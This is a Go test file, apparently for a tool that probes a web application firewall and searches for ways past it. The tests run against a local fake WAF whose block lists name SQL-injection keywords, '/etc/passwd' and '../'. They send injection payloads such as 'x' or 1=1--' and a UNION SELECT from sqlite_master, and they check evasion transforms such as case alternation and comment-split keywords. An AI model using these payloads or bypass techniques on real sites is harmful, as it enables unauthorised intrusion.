package main

import (
	"context"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

func fakeWAF(t *testing.T, rules []string, backendMarker string) *httptest.Server {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("search")
		low := strings.ToLower(q)
		for _, rule := range rules {
			if strings.Contains(low, rule) {
				w.WriteHeader(http.StatusForbidden)
				w.Write([]byte("<h1>403 Access Denied</h1><p>Your request has been blocked by our Web Application Firewall</p>"))
				return
			}
		}
		w.WriteHeader(http.StatusOK)
		body := "<html><title>loja</title><body>resultados para " + q + "</body></html>"
		if backendMarker != "" && strings.Contains(q, "'") {
			body = "<b>Fatal error</b>: Uncaught PDOException: " + backendMarker + " syntax error"
		}
		w.Write([]byte(body))
	}))
	t.Cleanup(srv.Close)
	return srv
}

func baseCfg(u string) *config {
	return &config{
		rawURL: u, method: "GET", mode: "tokens", tpl: "TOKEN", class: "all",
		conc: 8, timeout: 5 * time.Second, quiet: true,
	}
}

func TestCalibrateDetectsStatusOracle(t *testing.T) {
	srv := fakeWAF(t, []string{" or ", " and ", "union", "script", "/etc/passwd", "../"}, "")
	cfg := baseCfg(srv.URL + "/?search=FUZZ")
	o, err := calibrate(context.Background(), newProber(cfg), cfg)
	if err != nil {
		t.Fatalf("calibrate: %v", err)
	}
	if o.kind != "status" || o.blockStatus != 403 {
		t.Fatalf("esperava oráculo de status 403, veio kind=%s status=%d", o.kind, o.blockStatus)
	}
}

func TestCalibrateNoWAF(t *testing.T) {
	srv := fakeWAF(t, nil, "")
	cfg := baseCfg(srv.URL + "/?search=FUZZ")
	o, err := calibrate(context.Background(), newProber(cfg), cfg)
	if err != nil {
		t.Fatalf("calibrate: %v", err)
	}
	if o.kind != "none" {
		t.Fatalf("alvo sem WAF gerou oráculo %q", o.kind)
	}
}

func TestTokensSeparaBloqueadoDeLiberado(t *testing.T) {
	srv := fakeWAF(t, []string{" or ", " and ", "||", "order by", "group_concat"}, "")
	cfg := baseCfg(srv.URL + "/?search=FUZZ")
	cfg.tpl = "a TOKEN b"
	cfg.class = "sqli"
	p := newProber(cfg)
	o, err := calibrate(context.Background(), p, cfg)
	if err != nil {
		t.Fatalf("calibrate: %v", err)
	}
	blocked := map[string]bool{}
	for _, tk := range tokenDict {
		if tk.class != "sqli" {
			continue
		}
		r := p.do(context.Background(), strings.ReplaceAll(cfg.tpl, "TOKEN", tk.value))
		if o.blocked(r) {
			blocked[tk.value] = true
		}
	}
	for _, want := range []string{"or", "and", "||", "order by", "group_concat("} {
		if !blocked[want] {
			t.Errorf("token %q deveria ter sido classificado como bloqueado", want)
		}
	}
	for _, want := range []string{"union", "select", "sqlite_master", "--"} {
		if blocked[want] {
			t.Errorf("token %q NÃO deveria ter sido classificado como bloqueado", want)
		}
	}
}

func TestBisectAchaGatilhoMinimo(t *testing.T) {
	srv := fakeWAF(t, []string{"group_concat"}, "")
	cfg := baseCfg(srv.URL + "/?search=FUZZ")
	cfg.mode = "bisect"
	cfg.payload = "zzz' UNION SELECT group_concat(name) FROM sqlite_master--"
	cfg.blockSt = 403
	p := newProber(cfg)
	o, err := calibrate(context.Background(), p, cfg)
	if err != nil {
		t.Fatalf("calibrate: %v", err)
	}
	if o.kind != "status" {
		t.Fatalf("-block-code deveria forçar oráculo de status, veio %q", o.kind)
	}
	if n := modeBisect(context.Background(), p, cfg, o); n != 1 {
		t.Fatalf("bisect devolveu %d", n)
	}
}

func TestBypassEncontraTransformacao(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		q := r.URL.Query().Get("search")
		if strings.Contains(q, "' or 1=1") {
			w.WriteHeader(http.StatusForbidden)
			w.Write([]byte("Access Denied — Web Application Firewall"))
			return
		}
		w.WriteHeader(http.StatusOK)
		w.Write([]byte("<html><title>loja</title>ok SQLSTATE[HY000]</html>"))
	}))
	defer srv.Close()

	cfg := baseCfg(srv.URL + "/?search=FUZZ")
	cfg.mode = "bypass"
	cfg.payload = "x' or 1=1--"
	cfg.hit = "SQLSTATE"
	cfg.blockStr = "Access Denied"
	p := newProber(cfg)
	o, err := calibrate(context.Background(), p, cfg)
	if err != nil {
		t.Fatalf("calibrate: %v", err)
	}
	if o.kind != "substr" {
		t.Fatalf("-block-str deveria forçar oráculo de substring, veio %q", o.kind)
	}
	if n := modeBypass(context.Background(), p, cfg, o); n == 0 {
		t.Fatal("nenhuma transformação passou, esperava ao menos a de caixa")
	}
}

func TestTransformacoesPreservamEstrutura(t *testing.T) {
	in := "a' UNION SELECT 1,2 FROM x--"
	for _, tr := range buildTransforms() {
		got := tr.fn(in)
		if got == "" {
			t.Errorf("transformação %s devolveu vazio", tr.name)
		}
	}
	if got := altCase("union"); got != "UnIoN" {
		t.Errorf("altCase: %q", got)
	}
	if got := doubleKeyword("SELECT"); !strings.Contains(got, "SELECT") || got == "SELECT" {
		t.Errorf("doubleKeyword: %q", got)
	}
	if got := splitKeyword("UNION"); !strings.Contains(got, "/**/") {
		t.Errorf("splitKeyword: %q", got)
	}
}
